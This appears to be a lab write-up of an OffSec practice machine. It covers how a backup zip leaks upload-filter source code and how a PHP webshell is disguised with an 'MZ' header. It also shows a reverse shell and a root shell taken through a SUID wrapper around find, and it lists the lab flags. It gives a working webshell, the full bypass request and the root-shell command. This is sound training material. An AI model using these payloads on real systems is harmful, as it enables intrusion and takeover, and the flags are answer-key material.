# Lab Report - Mzeeav


# Overview 
---
- **Difficulty**: Intermediate
- **Community Rating**: Intermediate
- **Platform**: Linux
- **Link**: https://portal.offsec.com/machine/mzeeav-150716/overview/details

## Resolution Summary 
---
An exposed backup directory on a web application (port 80) allows for source code disclosure, leading to exploitation of a file upload vulnerability - while bypassing filter(s) in place using the source code - resulting in a foothold on the target. Finally, a custom binary with SUID bit set - which was a wrapper for the `find` binary - was abused to gain a root shell.

# Information Gathering 
---
- To begin with, we performed an Nmap scan in order to reveal available services. We noticed a web application running on port 80: 
```bash
sudo nmap 192.168.116.33 -p- -sCV
```
<p align="center">
  <img src="./assets/Screenshots/1.png" />
</p>


- The web application allowed us to upload PE files in order to verify them with an AV engine: 
```bash
http://192.168.116.33/
```
<p align="center">
  <img src="./assets/Screenshots/2.png" />
</p>


- While keeping that in mind, we fuzzed for web directories and discovered a `backups` and `upload` directory:
	- The `upload` directory is worth mentioning here, as it will be useful if we can upload malicious (executable) files.
```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt:FUZZ -u http://192.168.116.33/FUZZ -t 180 -ic
```
<p align="center">
  <img src="./assets/Screenshots/3.png" />
</p>


- We noticed a `zip` file under the `/backups` directory, which we downloaded on our local machine for further inspection: 
```bash
http://192.168.116.33/backups/
```
<p align="center">
  <img src="./assets/Screenshots/4.png" />
</p>


- After extracting its content, we could find a backup of the web root's directory, allowing us to access available files and their source code: 
```bash
unzip backup.zip
```
<p align="center">
  <img src="./assets/Screenshots/5.png" />
</p>


# Exploitation 
---
- Following that, we inspected closely the `upload.php` file in order to uncover any vulnerability in the upload form.
- Given the source code, we can conclude that:
	- Uploaded files can be accessed at `/upload/[filename]`
	- The filter only checks for the 2 first bytes of the file, convert them to Hex, then compare them to `4D5A`
```bash
cat var/www/html/upload.php
```
<p align="center">
  <img src="./assets/Screenshots/6.png" />
</p>


- Next, we attempted to access the uploaded files.
- Directory listing was not enabled, but we could easily download uploaded files if we knew their filenames: 
```bash
http://192.168.116.33/upload/
```
<p align="center">
  <img src="./assets/Screenshots/7.png" />
</p>


```bash
http://192.168.116.33/upload/wget.exe
```
<p align="center">
  <img src="./assets/Screenshots/8.png" />
</p>


- Our first test consisted of uploaded a benign/expected file (the one we just downloaded) and catch the POST request in Burp Suite. This helped us both verify the intended behavior of the file upload feature as well as having a sample request of a successful upload attempt:
```bash
http://192.168.116.33/
```
<p align="center">
  <img src="./assets/Screenshots/9.png" />
</p>


- Afterwards, we created a simple PHP webshell: 
```bash
echo '<?php system($_REQUEST["cmd"]); ?>' > webshell.php
```

- Then we converted the `4D5A` Hex string back to raw bytes (and not binaries). We used a small PHP script for that purpose. We obtained the `MZ` string.
	- Not that it can also be done online using any Hex to ASCII converter
```php
<?php
$hex = "4D5A";
echo hex2bin($hex);
?>
```
<p align="center">
  <img src="./assets/Screenshots/10.png" />
</p>


- Having all that in mind, we uploaded the webshell, intercepted the request with `Burp Suite Repeater`, added the `MZ` string on top of the webshell, then forwarded the request, which was successful: 
```HTTP
POST /upload.php HTTP/1.1
Host: 192.168.116.33
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: http://192.168.116.33/
Content-Type: multipart/form-data; boundary=----geckoformboundary162de1487dcc71e8ce41786057dd89e3
Content-Length: 262
Origin: http://192.168.116.33
Connection: keep-alive
Priority: u=0

------geckoformboundary162de1487dcc71e8ce41786057dd89e3
Content-Disposition: form-data; name="file"; filename="webshell.php"
Content-Type: application/x-php

MZ
<?php system($_REQUEST["cmd"]); ?>

------geckoformboundary162de1487dcc71e8ce41786057dd89e3--
```
<p align="center">
  <img src="./assets/Screenshots/11.png" />
</p>


- Finally, we could access the file and confirm RCE: 
```bash
http://192.168.116.33/upload/webshell.php?cmd=id
```
<p align="center">
  <img src="./assets/Screenshots/12.png" />
</p>


- Following that, we uploaded a PHP reverse shell in the same fashion (by adding the `MZ` string at the very top of the file) and gained a shell session on the target:
	- Don't forget to set up a listener too
```bash
http://192.168.116.33/upload/php-reverse-shell.php
```
<p align="center">
  <img src="./assets/Screenshots/13.png" />
</p>


# Privilege Escalation 
---
- We noticed an unusual/custom SUID binary on the target: 
```bash
find / -perm -4000 -exec ls -ldb {} \; 2>/dev/null
```
<p align="center">
  <img src="./assets/Screenshots/14.png" />
</p>


- Since we could not read the file, we couldn't sue tools such as `strings` or `strace` to better understand the tool's behavior. However, it seemed to perform some kind of directory listing: 
```bash
/opt/fileS /home/
```
<p align="center">
  <img src="./assets/Screenshots/16.png" />
</p>


- We forced an error by providing a dummy argument, which revealed an error message. A quick search on the interned allowed us to rightfully assume that the custom binary was a wrapper for the `find` binary: 
```bash
/opt/fileS -fake
```
<p align="center">
  <img src="./assets/Screenshots/15.png" />
</p>


- Our assumption was confirmed by running the following commands and getting the same output: 
```bash
/opt/fileS /home/
find /home/
```
<p align="center">
  <img src="./assets/Screenshots/17.png" />
</p>


- Finally, we obtained a root shell by abusing the `SUID` bit set on the `find` binary: 
```bash
/opt/fileS . -exec /bin/sh -p \; -quit
```
<p align="center">
  <img src="./assets/Screenshots/18.png" />
</p>


- We proceeded to collect the flags: 
```bash
cat /home/avuser/local.txt && cat /root/proof.txt && whoami && ip a
```
- Note: I forgot to take the last screenshot...

# Trophy 
---
**User.txt → `dd2fd8176ceeb3f7d407546b3aead0e0`  

**Root.txt → `8c002c8e7d77d1bbf4526279c02c2938`**

# Lessons Learned
---
- When you encounter an unknown binary, you should try and force an error, as the error message may reveal the underlying operations performed / tools used.
